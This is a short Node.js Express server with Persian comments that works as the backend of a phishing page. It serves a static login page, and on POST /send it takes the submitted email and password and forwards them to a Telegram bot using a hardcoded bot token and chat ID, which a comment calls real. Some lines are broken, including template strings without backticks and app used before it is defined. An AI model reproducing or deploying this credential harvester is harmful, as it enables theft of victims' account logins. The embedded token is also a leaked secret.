app.use(express.static(__dirname));
const express = require('express');
const bodyParser = require('body-parser');
const axios = require('axios');

const app = express();
app.use(bodyParser.urlencoded({ extended: true }));

// این خط باعث میشه فایل‌های استاتیک (index.html, style.css, عکس‌ها) سرو بشن
app.use(express.static(__dirname));

// اینجا توکن بات تلگرام و آیدی چت خودت رو بذار
const TELEGRAM_TOKEN = "8486705782:AAEmApadzTT2U2RtTMWVlR4qG9Znz5vNC2o"; // توکن واقعی بات
const CHAT_ID = "5632929746"; // آیدی عددی چت خودت
// مسیر دریافت داده‌های فرم
app.post('/send', async (req, res) => {
  const { email, password } = req.body;
  const message = 📩 New Login:\nEmail: ${email}\nPassword: ${password};

  try {
    await axios.post(https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage, {
      chat_id: CHAT_ID,
      text: message
    });
    res.send("✅ Sent to Telegram!");
  } catch (err) {
    console.error(err);
    res.send("❌ Error sending to Telegram");
  }
});

// اجرای سرور
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(Server running on port ${PORT}));